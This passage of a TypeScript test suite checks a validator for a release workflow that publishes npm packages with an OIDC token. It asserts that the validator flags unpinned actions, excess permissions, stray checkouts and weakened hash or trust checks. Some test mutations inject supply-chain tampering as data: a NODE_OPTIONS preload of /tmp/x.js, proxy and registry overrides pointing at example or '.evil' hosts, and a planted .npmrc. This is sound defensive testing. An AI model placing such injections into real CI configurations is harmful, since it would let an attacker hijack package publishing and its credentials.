      );
      expect(problemsOf(mutated(/actions\/setup-node@[0-9a-f]{40}/, 'actions/setup-node@v5', 'release'))).toContain(
        '"actions/setup-node@v5" is not pinned to a commit',
      );
      expect(problemsOf(mutated(/actions\/setup-node@[0-9a-f]{40}/, 'actions/setup-node@' + 'a'.repeat(39), 'stage'))).toContain(
        'is not pinned to a commit',
      );
      expect(problemsOf(mutated(/actions\/upload-artifact@[0-9a-f]{40}/, 'actions/upload-artifact@v7'))).toContain(
        '"actions/upload-artifact@v7" is not pinned to a commit',
      );
      expect(problemsOf(mutated(/actions\/download-artifact@[0-9a-f]{40}/, 'actions/download-artifact@v8'))).toContain(
        '"actions/download-artifact@v8" is not pinned to a commit',
      );
    });

    it.each([
      ['a quoted key', '"uses":'],
      ['a space before the colon', 'uses :'],
      ['single quotes', "'uses':"],
    ])('sees a uses key written with %s', (_form, key) => {
      const unpinned = `      - ${key} actions/cache@v4\n`;

      expect(problemsOf(mutated(installStep, unpinned + installStep))).toContain('"actions/cache@v4" is not pinned to a commit');
      expect(problemsOf(mutated(installStep, `      - ${key} softprops/action-gh-release@v2\n${installStep}`))).toContain(
        'a release action',
      );
      expect(problemsOf(mutated(installStep, `      - ${key} actions/checkout@v5\n${installStep}`))).toContain(
        'is not pinned to a commit',
      );
      expect(problemsOf(mutated(/uses: actions\/setup-node@[0-9a-f]{40}/, `${key} actions/setup-node@v5`, 'release'))).toContain(
        'is not pinned to a commit',
      );
    });

    it('sees an action after the guard however its uses key is written', () => {
      for (const key of ['"uses":', 'uses :']) {
        expect(problemsOf(mutated(installStep, `      - ${key} actions/setup-node@${'a'.repeat(40)}\n${installStep}`))).toContain(
          'uses an action after the guard',
        );
      }
    });

    it('refuses a write permission but contents and id-token', () => {
      expect(problemsOf(mutated('      contents: write', '      contents: write\n      pull-requests: write'))).toContain(
        '"pull-requests: write"',
      );
      expect(problemsOf(mutated('      id-token: write', '      id-token: write\n      packages: write'))).toContain(
        '"packages: write"',
      );
    });

    it('lets only the two known jobs write: contents in the job after the staging, id-token in the staging job', () => {
      expect(problemsOf(mutated('      contents: read\n', '      contents: write\n', 'stage'))).toContain(
        'the job "stage" asks for "contents: write"',
      );
      expect(
        problemsOf(
          `${real}\n  third:\n    runs-on: ubuntu-latest\n    permissions:\n      contents: write\n    steps:\n      - run: echo\n`,
        ),
      ).toContain('the job "third" asks for "contents: write"');
      expect(
        problemsOf(
          `${real}\n  third:\n    runs-on: ubuntu-latest\n    permissions:\n      pull-requests: write\n    steps:\n      - run: echo\n`,
        ),
      ).toContain('the job "third" asks for "pull-requests: write"');
      expect(problemsOf(mutated('      contents: write', '      contents: write\n      id-token: write'))).toContain(
        'the job "release" has "id-token: write" but stages nothing',
      );
      expect(problemsOf(mutated('      id-token: write', '', 'stage'))).toContain('without "id-token: write"');
    });

    it('stages from the protected environment, in the staging job and in no other', () => {
      expect(problemsOf(mutated('    environment: npm-release\n', '', 'stage'))).toContain(
        'the job "stage" stages without "environment: npm-release"',
      );
      expect(problemsOf(mutated('    environment: npm-release', '    environment: other', 'stage'))).toContain(
        'the job "stage" stages without "environment: npm-release"',
      );
      expect(
        problemsOf(
          mutated(
            '    permissions:\n      contents: write',
            '    environment: npm-release\n    permissions:\n      contents: write',
            'release',
          ),
        ),
      ).toContain('the job "release" has an "environment:"');
    });

    it('wants the trust script to pass the environment', () => {
      const directory = tempDir('marmeon-check-release-');

      mkdirSync(join(directory, 'scripts'));
      writeFileSync(
        join(directory, 'scripts/npm-trust.sh'),
        '#!/usr/bin/env bash\nnpm trust github "$package" --repository marmeon/marmeon --file release.yml --allow-stage-publish --yes\n',
      );
      expect(checkTrust(directory)).toEqual([expect.stringContaining('does not pass --environment npm-release')]);
      expect(checkTrust(root)).toEqual([]);
    });

    it('wants the default permissions exactly "contents: read" — a blank line does not end the block early', () => {
      expect(
        problemsOf(mutated('permissions:\n  contents: read\n', 'permissions:\n  contents: read\n\n  id-token: write\n')),
      ).toContain('default "permissions:"');
    });

    it("wants a grant in every job's own permissions block — an empty one may read as unset", () => {
      expect(
        problemsOf(mutated('    permissions:\n      contents: read\n    outputs:', '    permissions:\n    outputs:', 'build')),
      ).toContain('the job "build" has no "permissions:" block of its own');
    });

    it('wants one workflow-level permissions block and every grant on an indented line', () => {
      expect(problemsOf(mutated('permissions:\n  contents: read\n', 'permissions: contents: read\n'))).toContain(
        'exactly one workflow-level "permissions:"',
      );
      expect(
        problemsOf(
          mutated('permissions:\n  contents: read\n', 'permissions:\n  contents: read\npermissions:\n  contents: read\n'),
        ),
      ).toContain('exactly one workflow-level "permissions:"');
      expect(
        problemsOf(
          mutated(
            '    permissions:\n      contents: read\n    outputs:',
            '    permissions: contents: read\n    outputs:',
            'build',
          ),
        ),
      ).toContain('has its permissions on the "permissions:" line');
    });

    it('refuses a scope a job names twice — GitHub would refuse the whole workflow', () => {
      expect(
        problemsOf(
          mutated(
            '    permissions:\n      contents: read\n    outputs:',
            '    permissions:\n      contents: read\n      contents: read\n    outputs:',
            'build',
          ),
        ),
      ).toContain('names contents twice');
    });

    describe('a write grant of the build job, spelled so that a plain-text reader misses it', () => {
      const build = (grant: string) =>
        mutated(
          '    permissions:\n      contents: read\n    outputs:',
          `    permissions:\n      contents: read\n${grant}\n    outputs:`,
          'build',
        );

      it.each([
        ['a quoted id-token key', '      "id-token": write', 'the job "build" asks for "id-token: write"'],
        ['a quoted contents key', '      "contents": write', 'the job "build" asks for "contents: write"'],
        ['a quoted value', '      contents: "write"', 'the job "build" asks for "contents: write"'],
        ['an explicit key', '      ? id-token\n      : write', 'an explicit key'],
        ['an escaped key', '      "id\\x2dtoken": write', 'an escaped quoted key'],
        ['an escaped value', '      contents: "wr\\x69te"', 'has the permission'],
        ['an alias', '      id-token: *w', 'anchor, alias or tag'],
        ['a tag', '      id-token: !!str write', 'anchor, alias or tag'],
      ])('refuses %s', (_name, grant, problem) => {
        expect(problemsOf(build(grant))).toContain(problem);
      });
    });

    it('gives the OIDC token to the staging job only — not to the build job, which runs the repository’s code', () => {
      const withToken = mutated(
        '    permissions:\n      contents: read\n    outputs:',
        '    permissions:\n      contents: read\n      id-token: write\n    outputs:',
        'build',
      );

      expect(problemsOf(withToken)).toContain('the job "build" has "id-token: write" but stages nothing');
    });

    it('keeps the default exactly contents: read — no further scope for every job', () => {
      expect(problemsOf(mutated('permissions:\n  contents: read\n', 'permissions:\n  contents: write\n'))).toContain(
        'default "permissions:"',
      );
      expect(
        problemsOf(mutated('permissions:\n  contents: read\n', 'permissions:\n  contents: read\n  id-token: write\n')),
      ).toContain('default "permissions:"');
      expect(
        problemsOf(mutated('permissions:\n  contents: read\n', 'permissions:\n  id-token: write\n  contents: read\n')),
      ).toContain('default "permissions:"');
    });

    it('wants a permissions: block on every job — the split cannot be undone by a default that grants id-token', () => {
      const own = '    permissions:\n      contents: read\n    outputs:';
      const undone = mutated(own, '    outputs:', 'build').replace(
        'permissions:\n  contents: read\n',
        'permissions:\n  contents: read\n  id-token: write\n',
      );

      expect(problemsOf(undone)).toContain('the job "build" has no "permissions:" block');
      expect(problemsOf(undone)).toContain('default "permissions:"');
      expect(
        problemsOf(mutated('    permissions:\n      contents: write # the tag and the draft GitHub Release\n', '', 'release')),
      ).toContain('the job "release" has no "permissions:" block');
    });

    it('wants the job after the staging to depend on it, and on the build job', () => {
      expect(problemsOf(mutated('    needs: [build, stage]\n', ''))).toContain('0 jobs run after the staging job');
      expect(problemsOf(mutated('    needs: [build, stage]\n', ''))).toContain('github.token without a release job');
      expect(problemsOf(mutated('    needs: [build, stage]\n', '    needs: stage\n'))).toContain(
        'the job "release" waits for the build job too',
      );
    });

    it('wants the staging job to wait for exactly the build job', () => {
      expect(problemsOf(mutated('    needs: build\n', '', 'stage'))).toContain('the staging job waits for 0 jobs');
      expect(problemsOf(mutated('    needs: build\n', '    needs: [build, release]\n', 'stage'))).toContain(
        'the staging job waits for 2 jobs',
      );
    });

    it('wants exactly one staging job, on a GitHub-hosted runner, and the build to run pack:check and check-release', () => {
      expect(
        problemsOf(`${real}\n  again:\n    runs-on: ubuntu-latest\n    steps:\n      - run: npm stage publish ./x.tgz\n`),
      ).toContain('2 jobs stage the packages');
      expect(problemsOf(mutated('    runs-on: ubuntu-latest\n', '    runs-on: self-hosted\n', 'stage'))).toContain(
        'must run on a GitHub-hosted runner',
      );
      expect(problemsOf(mutated('pnpm run ci --only build,pack:check,check-release', 'pnpm run ci --only build'))).toContain(
        'runs pack:check before the tarballs are packed',
      );
      expect(
        problemsOf(mutated('pnpm run ci --only build,pack:check,check-release', 'pnpm run ci --only build,pack:check')),
      ).toContain('runs check-release before the tarballs are packed');
    });

    it('refuses npm publish, a plain pnpm publish, pnpm stage and a token', () => {
      const cd = 'cd "$TARBALLS"';

      expect(problemsOf(mutated(cd, `npm publish && ${cd}`, 'stage'))).toContain('"npm publish"');
      expect(problemsOf(mutated(cd, `pnpm publish -r && ${cd}`, 'stage'))).toContain('a plain "pnpm publish"');
      expect(problemsOf(mutated(installStep, `      - run: pnpm run release:stage\n${installStep}`))).toContain(
        'pnpm stage or release:stage',
      );
      expect(problemsOf(mutated(installStep, `      - run: pnpm stage publish -r\n${installStep}`))).toContain(
        'pnpm stage or release:stage',
      );
      expect(
        problemsOf(
          mutated('node-version-file: .nvmrc', 'node-version-file: .nvmrc\n          registry-url: https://registry.npmjs.org'),
        ),
      ).toContain('registry-url');
    });

    it('refuses an if: or continue-on-error: on a step or on a job', () => {
      expect(problemsOf(mutated('      - id: guard\n', '      - id: guard\n        if: false\n'))).toContain(
        '"if:" or "continue-on-error:"',
      );
      expect(problemsOf(mutated('      - id: guard\n', '      - id: guard\n        continue-on-error: true\n'))).toContain(
        '"if:" or "continue-on-error:"',
      );
      expect(
        problemsOf(mutated('    timeout-minutes: 30\n', "    timeout-minutes: 30\n    if: github.ref == 'refs/heads/main'\n")),
      ).toContain('"if:" or "continue-on-error:"');
      expect(problemsOf(mutated('    timeout-minutes: 10\n', '    timeout-minutes: 10\n    if: always()\n'))).toContain(
        '"if:" or "continue-on-error:"',
      );
    });

    it('wants every checkout without persisted credentials', () => {
      expect(problemsOf(mutated(/ {10}persist-credentials: false.*\n/, '', 'build'))).toContain(
        'the job "build" checks out without "persist-credentials: false"',
      );
      expect(problemsOf(mutated(/ {10}persist-credentials: false.*\n/, '', 'release'))).toContain(
        'the job "release" checks out without "persist-credentials: false"',
      );
    });
  });

  describe('the build job: the guard and the release commit', () => {
    it('does not take a line of a heredoc for the guard step', () => {
      const heredoc =
        "      - id: guard\n        run: |\n          cat <<'EOF'\n          run: node scripts/release-guard.ts\n          EOF\n";

      expect(problemsOf(mutated(guardStep, heredoc))).toContain(
        'the job "build" has no one step with the id "guard" that runs exactly `node scripts/release-guard.ts`',
      );
    });

    it('wants the guard step', () => {
      expect(problemsOf(mutated(guardStep, ''))).toContain('has no step "node scripts/release-guard.ts" with the id "guard"');
      expect(problemsOf(mutated(guardStep, '      - run: node scripts/release-guard.ts\n'))).toContain(
        'has no step "node scripts/release-guard.ts" with the id "guard"',
      );
      expect(problemsOf(mutated(guardStep, '      - id: guard\n        run: node scripts/release-guard.ts --force\n'))).toContain(
        'has no step "node scripts/release-guard.ts"',
      );
    });

    it('refuses the guard only in a comment', () => {
      expect(problemsOf(mutated(guardStep, '      # - id: guard\n      #   run: node scripts/release-guard.ts\n'))).toContain(
        'has no step "node scripts/release-guard.ts"',
      );
    });

    it('refuses the guard in another job', () => {
      expect(problemsOf(`${mutated(guardStep, '')}\n  other:\n    runs-on: ubuntu-latest\n    steps:\n${guardStep}`)).toContain(
        'has no step "node scripts/release-guard.ts"',
      );
    });

    it('wants the guard before the install, the checks and the packing', () => {
      expect(problemsOf(mutated(guardStep, '').replace(installStep, `${installStep}${guardStep}`))).toContain(
        'pnpm install must come after the guard',
      );
      expect(problemsOf(mutated(guardStep, '').replace(packStep, `${packStep}${guardStep}`))).toContain(
        'pnpm install must come after the guard',
      );
    });

    it('wants packing after pack:check', () => {
      const check = step('      - run: pnpm run ci --only');

      expect(problemsOf(real.replace(check, '').replace(packStep, `${packStep}${check}`))).toContain(
        'packing must come after pack:check',
      );
      expect(problemsOf(real.replace(check, ''))).toContain('pack:check must come after pnpm install');
    });

    it('refuses a script before the guard', () => {
      expect(problemsOf(mutated(guardStep, `      - run: node scripts/other.ts\n${guardStep}`))).toContain(
        'runs a script before the guard',
      );
    });

    it('refuses a checkout, a switch or a reset after the guard', () => {
      const commands = [
        'git checkout main',
        'git switch main',
        'git reset --hard origin/main',
        'git -C . checkout main',
        'git restore .',
        'git pull',
        'git merge origin/main',
        'git worktree add ../x main',
        'git stash',
        'git read-tree HEAD',
        'git apply x.patch',
        'git am x.patch',
      ];

      for (const command of commands) {
        expect(problemsOf(mutated(installStep, `      - run: ${command}\n${installStep}`)), command).toContain(
          'checks out or moves the tree after the guard',
        );
      }

      expect(problemsOf(mutated(installStep, `      - uses: ${checkoutPin}\n${installStep}`))).toContain(
        'checks out or moves the tree after the guard',
      );
      expect(
        problemsOf(mutated(installStep, `      - run: |\n          echo hi\n          git checkout main\n${installStep}`)),
      ).toContain('checks out or moves the tree after the guard');
    });

    it('allows only run steps after the guard', () => {
      expect(problemsOf(mutated(installStep, `      - uses: ${setupNode}\n${installStep}`))).toContain(
        'uses an action after the guard',
      );
    });

    it('wants the checkout with the whole history', () => {
      expect(problemsOf(mutated(/ {10}fetch-depth: 0.*\n/, ''))).toContain('"fetch-depth: 0"');
      expect(problemsOf(mutated(/ {10}fetch-depth: 0.*\n/, '          fetch-depth: 1\n'))).toContain('"fetch-depth: 0"');
    });

    it('wants the packing step exactly: HEAD is the release commit, the tree is clean, the tarballs go to one directory', () => {
      const wanted = 'packs with exactly';

      expect(problemsOf(mutated('          test "$(git rev-parse HEAD)" = "$COMMIT"\n', '', 'build'))).toContain(wanted);
      expect(problemsOf(mutated('          status=$(git status --porcelain)\n', '', 'build'))).toContain(wanted);
      expect(problemsOf(mutated('          test -z "$status"\n', '', 'build'))).toContain(wanted);
      expect(
        problemsOf(mutated('          test -z "$status"\n', '          test -z "$(git status --porcelain)"\n', 'build')),
      ).toContain(wanted);
      expect(
        problemsOf(
          mutated(
            'node scripts/release-pack.ts "$RUNNER_TEMP/tarballs"',
            'node scripts/release-pack.ts "$RUNNER_TEMP/other"',
            'build',
          ),
        ),
      ).toContain(wanted);
      expect(problemsOf(mutated('COMMIT: ${{ steps.guard.outputs.commit }}', 'COMMIT: ${{ github.sha }}'))).toContain(
        'takes COMMIT of it from the guard',
      );
      expect(problemsOf(mutated('      - id: pack\n', '      - id: other\n'))).toContain('packs in the step with the id "pack"');
    });

    it('wants the packing after the install, the checks and the guard, and no packing at all is a problem', () => {
      expect(problemsOf(mutated(packStep, ''))).toContain('packing must come after pack:check');
    });

    it('wants the guard’s commit, version, latest and dist-tag and the pack step’s sums as outputs', () => {
      for (const key of ['commit', 'version', 'latest', 'prerelease', 'dist-tag']) {
        expect(problemsOf(mutated(`      ${key}: \${{ steps.guard.outputs.${key} }}\n`, '', 'build')), key).toContain(
          `hands the guard's "${key}" on`,
        );
      }

      expect(problemsOf(mutated('      sums: ${{ steps.pack.outputs.sums }}\n', '', 'build'))).toContain(
        'hands the hash of SHA512SUMS on as the output "sums"',
      );
    });

    it('ends by uploading the artifact, pinned, for a day, and nothing else uses an action after the guard', () => {
      const wanted = 'ends by uploading the artifact';

      expect(problemsOf(mutated(uploadStep, ''))).toContain(wanted);
      expect(
        problemsOf(
          mutated(
            '          name: tarballs\n          path: ${{ runner.temp }}/tarballs\n          retention-days: 1',
            '          name: other\n          path: ${{ runner.temp }}/tarballs\n          retention-days: 1',
            'build',
          ),
        ),
      ).toContain(wanted);
      expect(problemsOf(mutated('retention-days: 1', 'retention-days: 90'))).toContain(wanted);
      expect(problemsOf(mutated(uploadStep, `${uploadStep}      - run: echo hi\n`))).toContain(wanted);
      expect(problemsOf(mutated(uploadStep, `${uploadStep}      - uses: actions/upload-artifact@${'a'.repeat(40)}\n`))).toContain(
        'uses an action after the guard',
      );
      expect(
        problemsOf(mutated(installStep, `      - uses: actions/upload-artifact@${'a'.repeat(40)}\n${installStep}`)),
      ).toContain('uses an action after the guard');
    });
  });

  describe('the staging job: the only one with the OIDC token', () => {
    const wanted = 'stages with exactly';

    it('has no checkout, because the repository’s code would run next to the token', () => {
      const checkout = '      - uses: ' + checkoutPin + '\n        with:\n          persist-credentials: false\n';
      const first = '      - uses: actions/download-artifact';

      expect(problemsOf(mutated(first, `${checkout}${first}`, 'stage'))).toContain('the job "stage" checks out the repository');
      expect(problemsOf(mutated(first, `${checkout}${first}`, 'stage'))).toContain('has exactly three steps');
    });

    it('installs and runs nothing of the repository: no pnpm, node, git, npm install or other npm command', () => {
      const cd = 'cd "$TARBALLS"';

      for (const command of [
        'pnpm install --frozen-lockfile',
        'pnpm run build',
        'npm ci',
        'npm install',
        'npm run build',
        'npm exec x',
        'npx x',
        'yarn',
        'corepack enable',
        'node scripts/other.ts',
        'git status',
        'bun x',
      ]) {
        expect(problemsOf(mutated(cd, `${command}\n          ${cd}`, 'stage')), command).toContain(
          'it holds the OIDC token: no pnpm, node, git or install',
        );
      }

      const commented = problemsOf(mutated(cd, `# ${'pnpm install'}\n          ${cd}`, 'stage'));

      expect(commented).not.toContain('no pnpm, node, git or install');
      expect(commented).toContain('inside a block scalar');
    });

    it('uses no action but the download of the artifact and setup-node', () => {
      const first = '      - uses: actions/download-artifact';

      expect(problemsOf(mutated(first, `      - uses: ${pnpmPin}\n${first}`, 'stage'))).toContain(
        'the job "stage" uses pnpm/action-setup@',
      );
      expect(problemsOf(mutated(first, `      - uses: actions/cache@${'a'.repeat(40)}\n${first}`, 'stage'))).toContain(
        'the job "stage" uses actions/cache@',
      );
    });

    it('has exactly three steps: the download, setup-node, the staging', () => {
      expect(problemsOf(mutated(stagingStep, `${stagingStep}      - run: echo hi\n`, 'stage'))).toContain(
        'has exactly three steps',
      );
      expect(problemsOf(mutated('          node-version: 26.10.0\n', '', 'stage'))).toContain('sets up Node with');
      expect(problemsOf(mutated(stagingStep, '', 'stage'))).toContain('0 jobs stage the packages');
    });

    it('downloads the artifact the build job uploads', () => {
      const wantedDownload = 'downloads the artifact "tarballs"';

      expect(problemsOf(mutated('          name: tarballs\n', '          name: other\n', 'stage'))).toContain(wantedDownload);
      expect(
        problemsOf(
          mutated('          path: ${{ runner.temp }}/tarballs\n', '          path: ${{ runner.temp }}/elsewhere\n', 'stage'),
        ),
      ).toContain(wantedDownload);
    });

    it('sets up the Node of .nvmrc — there is no checkout to read the file from', () => {
      const version = readFileSync(join(root, '.nvmrc'), 'utf8').trim();

      expect(real).toContain(`node-version: ${version}`);
      const repository = repositoryWithWorkflow(real);

      writeFileSync(join(repository, '.nvmrc'), '99.0.0\n');
      expect(checkWorkflow(repository).join('\n')).toContain('sets up Node with "node-version: 99.0.0"');
      writeFileSync(join(repository, '.nvmrc'), `${version}\n`);
      expect(checkWorkflow(repository)).toEqual([]);
      expect(
        problemsOf(mutated('          node-version: 26.10.0\n', '          node-version-file: .nvmrc\n', 'stage')),
      ).toContain('sets up Node with');
    });

    it('checks the hash of SHA512SUMS and of every tarball before the first npm stage publish, and stages the files SHA512SUMS names', () => {
      const hashCheck = '          printf \'%s  SHA512SUMS\\n\' "$SUMS" | sha512sum --check --strict -\n';

      expect(real).toContain(hashCheck);
      expect(problemsOf(mutated(hashCheck, '', 'stage'))).toContain(wanted);
      expect(problemsOf(mutated(hashCheck, hashCheck.replace('--strict ', ''), 'stage'))).toContain(wanted);
      expect(problemsOf(mutated('          sha512sum --check --strict SHA512SUMS\n', '', 'stage'))).toContain(wanted);
      expect(problemsOf(mutated(hashCheck, '', 'stage'))).toContain('before the first npm stage publish');
      expect(problemsOf(mutated('          set -o pipefail\n', '', 'stage'))).toContain(wanted);
      expect(problemsOf(mutated('          done < "$TARBALLS/SHA512SUMS"\n', '          done < /dev/null\n', 'stage'))).toContain(
        wanted,
      );
      expect(problemsOf(mutated('          cat SHA512SUMS\n', '', 'stage'))).toContain(wanted);
    });

    it('wants the trust check of every package after the hash checks and before the first npm stage publish', () => {
      const start = real.indexOf('          failures=0\n');
      const lastLine = '          test "$failures" = 0 || exit 1\n';
      const end = real.indexOf(lastLine) + lastLine.length;

      expect(start).toBeGreaterThan(0);
      const check = real.slice(start, end);
      const without = mutated(check, '', 'stage');

      expect(problemsOf(without)).toContain('trusted publisher of every package are checked before the first npm stage publish');
      expect(
        problemsOf(
          without.replace('          done < "$TARBALLS/SHA512SUMS"\n', `          done < "$TARBALLS/SHA512SUMS"\n${check}`),
        ),
      ).toContain(wanted);
      const hashCheck = '          printf \'%s  SHA512SUMS\\n\' "$SUMS" | sha512sum --check --strict -\n';

      expect(problemsOf(without.replace(hashCheck, `${check}${hashCheck}`))).toContain(wanted);
      expect(problemsOf(mutated(lastLine, '', 'stage'))).toContain(wanted);
      expect(problemsOf(mutated(' --max-time 10 -X POST', ' --max-time 10 -x http://proxy.example -X POST', 'stage'))).toContain(
        wanted,
      );
      for (const flag of [
        ' --registry=https://registry.npmjs.org/',
        ' --@marmeon:registry=https://registry.npmjs.org/',
        ' --scope=@marmeon',
        ' --strict-ssl=true',
        ' --proxy=null',
        ' --https-proxy=null',
        ' --cafile=null',
      ]) {
        expect(problemsOf(mutated(flag, '', 'stage')), flag).toContain(wanted);
      }

      expect(problemsOf(mutated('tar -tizf', 'tar -tzf', 'stage'))).toContain(wanted);
      expect(problemsOf(mutated('tar -xizOf', 'tar -xzOf', 'stage'))).toContain(wanted);
      expect(problemsOf(mutated('| cut -c1) || kinds=\n', ') || kinds=\n', 'stage'))).toContain(wanted);
      expect(problemsOf(mutated(' -X POST -H @-', ' -X POST -H "Authorization: Bearer $token"', 'stage'))).toContain(wanted);
    });

    it('refuses every other npm call, also inside the trust check', () => {
      const cat = '          cat SHA512SUMS\n';

      for (const line of [
        'npm view marmeon version',
        'npm whoami',
        'npm trust list marmeon',
        'echo npm:registry.npmjs.org.evil | npm ping',
      ]) {
        const problems = problemsOf(mutated(cat, `${cat}          ${line}\n`, 'stage'));

        expect(problems, line).toContain(wanted);
        expect(problems, line).toContain('it holds the OIDC token: no pnpm, node, git or install');
      }
    });

    it('refuses any file in the artifact besides SHA512SUMS and the tarballs it names — npm would read a planted .npmrc', () => {
      for (const line of ['          expected=', '          found=', '          test "$expected" = "$found"']) {
        const start = real.indexOf(line);

        expect(start, line).toBeGreaterThan(0);
        const text = real.slice(start, real.indexOf('\n', start) + 1);

        expect(problemsOf(mutated(text, '', 'stage')), line).toContain(wanted);
      }

      expect(problemsOf(mutated('find . -mindepth 1', 'find . -mindepth 1 -not -name ".*"', 'stage'))).toContain(wanted);
    });

    it('runs npm in an empty directory, on tarballs named by absolute path, without an npmrc of the user or the machine', () => {
      expect(problemsOf(mutated('          cd "$RUNNER_TEMP/empty"\n', '', 'stage'))).toContain(wanted);
      expect(problemsOf(mutated('"$TARBALLS/$name" --provenance', '"./$name" --provenance', 'stage'))).toContain(wanted);
      expect(
        problemsOf(
          mutated('NPM_CONFIG_USERCONFIG: ${{ runner.temp }}/no-userconfig', 'NPM_CONFIG_USERCONFIG: /tmp/npmrc', 'stage'),
        ),
      ).toContain('stages with the env');
      // npm exits 1 when both name /dev/null ("double-loading config").
      expect(
        problemsOf(
          mutated('NPM_CONFIG_USERCONFIG: ${{ runner.temp }}/no-userconfig', 'NPM_CONFIG_USERCONFIG: /dev/null', 'stage'),
        ),
      ).toContain('stages with the env');
      expect(
        problemsOf(
          mutated(
            'NPM_CONFIG_GLOBALCONFIG: ${{ runner.temp }}/no-globalconfig',
            'NPM_CONFIG_GLOBALCONFIG: ${{ runner.temp }}/no-userconfig',
            'stage',
          ),
        ),
      ).toContain('stages with the env');
      expect(problemsOf(mutated(/ {10}NPM_CONFIG_GLOBALCONFIG: .*\n/, '', 'stage'))).toContain('stages with the env');
    });

    it('starts npm with the two config files of the workflow (the same file for both makes npm exit 1)', () => {
      const dir = tempDir('marmeon-check-release-');
      const env = {
        ...process.env,
        NPM_CONFIG_USERCONFIG: join(dir, 'no-userconfig'),
        NPM_CONFIG_GLOBALCONFIG: join(dir, 'no-globalconfig'),
      };

      expect(spawnSync('npm', ['--version'], { env, encoding: 'utf8' }).status).toBe(0);
      const same = { ...env, NPM_CONFIG_USERCONFIG: '/dev/null', NPM_CONFIG_GLOBALCONFIG: '/dev/null' };

      expect(spawnSync('npm', ['--version'], { env: same, encoding: 'utf8' }).status).not.toBe(0);
    });

    it('validates the dist-tag before any npm call and passes it as --tag="$DIST_TAG"', () => {
      const check =
        '          if [[ "$VERSION" == *-rc.* ]]; then [[ "$DIST_TAG" == next ]] || { echo "::error::a release candidate goes out under next only"; exit 1; }; else [[ "$DIST_TAG" =~ ^latest(-[0-9]+(\\.[0-9]+)?)?$ ]] || { echo "::error::a release goes out under latest or latest-<line>, never next"; exit 1; }; fi\n';

      expect(problemsOf(mutated(check, '', 'stage'))).toContain(wanted);
      expect(problemsOf(mutated('^latest(-[0-9]+(\\.[0-9]+)?)?$', '^.*$', 'stage'))).toContain(wanted);
      // A candidate may only be staged under next, and nothing else may be: both halves of the check are pinned.
      expect(problemsOf(mutated('[[ "$DIST_TAG" == next ]] ||', '[[ "$DIST_TAG" =~ ^(next|latest)$ ]] ||', 'stage'))).toContain(
        wanted,
      );
      expect(problemsOf(mutated('"$VERSION" == *-rc.*', '"$VERSION" == *-beta.*', 'stage'))).toContain(wanted);
      expect(problemsOf(mutated('^latest(-[0-9]+(\\.[0-9]+)?)?$', '^(latest|next)(-[0-9]+(\\.[0-9]+)?)?$', 'stage'))).toContain(
        wanted,
      );
      expect(problemsOf(mutated('--tag="$DIST_TAG"', '--tag "$DIST_TAG"', 'stage'))).toContain(wanted);
    });

    it('takes the dist-tag and the prerelease flag from the guard, never from a workflow input or a literal', () => {
      const input = 'on:\n  workflow_dispatch:\n    inputs:\n      tag:\n        description: the dist-tag\n';

      expect(
        problemsOf(
          real
            .replace('on:\n  workflow_dispatch:\n', input)
            .replace('DIST_TAG: ${{ needs.build.outputs.dist-tag }}', 'DIST_TAG: ${{ inputs.tag }}'),
        ),
      ).toContain('a workflow input');
      expect(problemsOf(real.replace('on:\n  workflow_dispatch:\n', input))).toContain('a workflow input');
      expect(
        problemsOf(mutated('DIST_TAG: ${{ needs.build.outputs.dist-tag }}', 'DIST_TAG: ${{ github.event.inputs.tag }}', 'stage')),
      ).toContain('a workflow input');
      expect(problemsOf(mutated('--tag="$DIST_TAG"', '--tag=next', 'stage'))).toContain('sets a --tag other than');
      expect(problemsOf(mutated(' --prerelease="$PRERELEASE"', ' --prerelease'))).toContain('sets a --prerelease other than');
      expect(problemsOf(mutated(' --prerelease="$PRERELEASE"', ' --prerelease="${{ github.event.inputs.pre }}"'))).toContain(
        'sets a --prerelease other than',
      );
      expect(problemsOf(mutated(' --prerelease="$PRERELEASE"', ' --prerelease="$PRERELEASE" --tag latest'))).toContain(
        'sets a --tag other than',
      );
    });

    it('allows the step no other variable, and no env on the job, the workflow or another step', () => {
      const takes = 'stages with the env';

      expect(
        problemsOf(mutated('          SUMS: ${{', '          NODE_OPTIONS: --require /tmp/x.js\n          SUMS: ${{', 'stage')),
      ).toContain(takes);
      expect(
        problemsOf(
          mutated(
            '          NPM_CONFIG_USERCONFIG',
            '          NPM_CONFIG_REGISTRY: https://example.com\n          NPM_CONFIG_USERCONFIG',
            'stage',
          ),
        ),
      ).toContain(takes);
      expect(
        problemsOf(
          mutated(
            '    timeout-minutes: 25\n',
            '    timeout-minutes: 25\n    env:\n      NODE_OPTIONS: --require /tmp/x.js\n',
            'stage',
          ),
        ),
      ).toContain('has an env: besides');
      expect(
        problemsOf(
          mutated(
            "          package-manager-cache: false # the action's default restores a pnpm store by itself\n",
            '          package-manager-cache: false\n        env:\n          HTTPS_PROXY: http://example.com\n',
            'stage',
          ),
        ),
      ).toContain('has an env: besides');
      expect(problemsOf(mutated('\njobs:\n', '\nenv:\n  NODE_OPTIONS: --require /tmp/x.js\n\njobs:\n'))).toContain(
        'an env: for the whole workflow',
      );
    });

    it('stages every tarball with provenance, the public access and the guard’s dist-tag, and only one of the version', () => {
      expect(problemsOf(mutated(' --provenance', '', 'stage'))).toContain(wanted);
      expect(problemsOf(mutated(' --tag="$DIST_TAG"', '', 'stage'))).toContain(wanted);
      expect(problemsOf(mutated(' --tag="$DIST_TAG"', ' --tag=latest', 'stage'))).toContain(wanted);
      expect(problemsOf(mutated('"$TARBALLS/$name"', '"$TARBALLS"/*.tgz', 'stage'))).toContain(wanted);
      expect(problemsOf(mutated('          test "${name%-"$VERSION".tgz}" != "$name"\n', '', 'stage'))).toContain(wanted);
    });

    it('pins the job limit of the staging job to the arithmetic of its time gate', () => {
      for (const minutes of [5, 360])
        expect(
          problemsOf(mutated('    timeout-minutes: 25\n', `    timeout-minutes: ${minutes}\n`, 'stage')),
          String(minutes),
        ).toContain('"timeout-minutes: 25"');
      expect(problemsOf(mutated('    timeout-minutes: 25\n', '', 'stage'))).toContain('"timeout-minutes: 25"');
      // A step's own limit of 25 does not stand in for the job's.
      expect(
        problemsOf(
          mutated('    timeout-minutes: 25\n', '    timeout-minutes: 5\n', 'stage').replace(
            '        env:\n          TARBALLS:',
            '        timeout-minutes: 25\n        env:\n          TARBALLS:',
          ),
        ),
      ).toContain('"timeout-minutes: 25"');
    });

    it('wants --json, the fetch timeout, the time limit before every attempt, three attempts at most and no other npm call in the staging loop', () => {
      expect(problemsOf(mutated(' --cafile=null --fetch-timeout=60000 --json', ' --cafile=null --json', 'stage'))).toContain(
        wanted,
      );
